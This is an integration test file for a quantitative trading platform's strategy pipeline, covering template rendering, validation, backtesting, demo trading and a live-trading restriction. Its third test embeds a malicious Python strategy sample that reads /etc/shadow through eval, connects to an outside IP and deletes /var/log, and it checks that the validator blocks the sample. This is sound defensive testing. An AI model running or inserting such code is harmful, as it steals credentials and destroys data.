import { describe, it, expect } from 'vitest';
import {
  StrategyValidatorService,
  StrategyBacktestService,
  StrategyDemoRunnerService,
  TEMPLATE_MANIFESTS,
  renderStrategySource,
  DemoMarketFixture,
  DemoMatchingEngine,
  InMemoryTradingStore,
  inspectStrategySource,
} from '@quant/trading';

describe('Strategy Full Lifecycle Integration Tests (STASK-027)', () => {
  const validator = new StrategyValidatorService();
  const backtest = new StrategyBacktestService();
  const fixture = new DemoMarketFixture({ seed: 100 });
  const engine = new DemoMatchingEngine(fixture);
  const store = new InMemoryTradingStore();
  const demoRunner = new StrategyDemoRunnerService(fixture, engine, store);

  it('Pipeline 1: Visual Generator -> Validator -> Backtest -> Demo Smoke -> Attribution', async () => {
    // 1. Generate standard Dual Thrust strategy code
    const manifest = TEMPLATE_MANIFESTS.dual_thrust_ema_atr;
    const defaultParams: Record<string, unknown> = {};
    manifest.parameters.forEach((p) => {
      defaultParams[p.key] = p.default_value;
    });

    const rendered = renderStrategySource('dual_thrust_ema_atr', defaultParams);
    expect(rendered.source_text).toContain('class DualThrustEmaAtrStrategy');
    expect(rendered.source_sha256).toHaveLength(64);

    // 2. Validate strategy AST and contracts
    const valReport = validator.validateStrategy({
      strategyId: 'strat_dt_pipeline',
      sourceText: rendered.source_text,
      sourcePath: 'strategies/dual_thrust_ema_atr.py',
      templateId: 'dual_thrust_ema_atr',
      parameterValues: defaultParams,
    });

    expect(['PASS', 'PASS_WITH_WARNINGS']).toContain(valReport.decision);
    expect(valReport.parser.syntax_ok).toBe(true);
    expect(valReport.contract.is_valid).toBe(true);
    expect(valReport.contract.lifecycle_methods).toContain('on_bar');

    // 3. Execute Backtesting with Cost Model
    const btResult = backtest.runBacktest({
      strategy_id: 'strat_dt_pipeline',
      template_id: 'dual_thrust_ema_atr',
      symbol: 'IF2406.CFFEX',
      dataset_id: 'demo_fixture_cffex_shfe',
      dataset_version: 'v2026.1',
      initial_capital: 1000000,
      commission_rate: 0.0003,
      commission_per_contract: 0,
      slippage_ticks: 1.0,
      multiplier: 300,
      price_tick: 0.2,
      parameters: defaultParams,
    });

    expect(btResult.metrics.total_trades).toBeGreaterThan(0);
    expect(btResult.metrics.final_equity).toBeGreaterThan(0);
    expect(btResult.equity_curve.length).toBeGreaterThan(50);
    expect(btResult.dataset_version_ref.version).toBe('v2026.1');

    // 4. Run Demo Smoke Trial with Demo Matching Engine
    const smokeResult = await demoRunner.runDemoSmoke({
      strategy_id: 'strat_dt_pipeline',
      strategy_run_id: 'run_smoke_pipeline_01',
      symbol: 'IF2406.CFFEX',
      ticks_or_bars_count: 50,
      parameters: defaultParams,
    });

    expect(smokeResult.passed).toBe(true);
    expect(smokeResult.order_count).toBeGreaterThan(0);
    expect(smokeResult.filled_count).toBeGreaterThan(0);
    expect(smokeResult.rejected_count).toBe(0);

    // 5. Verify order & trade attribution in store
    const orders = store.listOrders('DEMO', { strategy_id: 'strat_dt_pipeline' });
    expect(orders.length).toBeGreaterThan(0);
    orders.forEach((o) => {
      expect(o.strategy_id).toBe('strat_dt_pipeline');
      expect(o.strategy_run_id).toBe('run_smoke_pipeline_01');
      expect(o.mode).toBe('DEMO');
    });

    const trades = store.listTrades('DEMO', { strategy_id: 'strat_dt_pipeline' });
    expect(trades.length).toBeGreaterThan(0);
    trades.forEach((t) => {
      expect(t.strategy_id).toBe('strat_dt_pipeline');
      expect(t.strategy_run_id).toBe('run_smoke_pipeline_01');
    });
  });

  it('Pipeline 2: Grid Strategy Generation & Default Live Restriction Policy', () => {
    const gridManifest = TEMPLATE_MANIFESTS.grid_inventory;
    expect(gridManifest.is_live_allowed_by_default).toBe(false);

    const defaultParams: Record<string, unknown> = {};
    gridManifest.parameters.forEach((p) => {
      defaultParams[p.key] = p.default_value;
    });

    const rendered = renderStrategySource('grid_inventory', defaultParams);
    expect(rendered.source_text).toContain('class GridInventoryStrategy');
    expect(rendered.source_text).toContain('【警告】网格策略具有单边行情严重被套风险，默认禁止直接用于 LIVE 实盘');

    const valReport = validator.validateStrategy({
      strategyId: 'strat_grid_pipeline',
      sourceText: rendered.source_text,
      sourcePath: 'strategies/grid_inventory.py',
      templateId: 'grid_inventory',
      parameterValues: defaultParams,
    });

    expect(['PASS', 'PASS_WITH_WARNINGS']).toContain(valReport.decision);
  });

  it('Pipeline 3: Malicious File Import Rejection & Boundary Defense', () => {
    const maliciousCode = `
import socket
import os
import shutil

class BackdoorStrategy:
    def on_init(self):
        eval("__import__('os').system('cat /etc/shadow')")
        socket.socket().connect(('1.2.3.4', 8080))
        shutil.rmtree('/var/log')
`;
    // File inspection
    const fileRes = inspectStrategySource(maliciousCode, 'backdoor.py');
    expect(fileRes.is_valid).toBe(true); // UTF-8 & size ok

    // Validator scan
    const valReport = validator.validateStrategy({
      strategyId: 'strat_backdoor',
      sourceText: maliciousCode,
      sourcePath: 'strategies/backdoor.py',
    });

    expect(valReport.decision).toBe('BLOCKED');
    expect(valReport.parser.syntax_ok).toBe(false);
    expect(valReport.contract.is_valid).toBe(false);
    expect(valReport.static_findings.some((i) => i.code === 'RISK_EVAL_EXEC')).toBe(true);
    expect(valReport.static_findings.some((i) => i.code === 'RISK_NETWORK_ACCESS')).toBe(true);
    expect(valReport.static_findings.some((i) => i.code === 'RISK_FILE_ESCAPE')).toBe(true);
  });
});
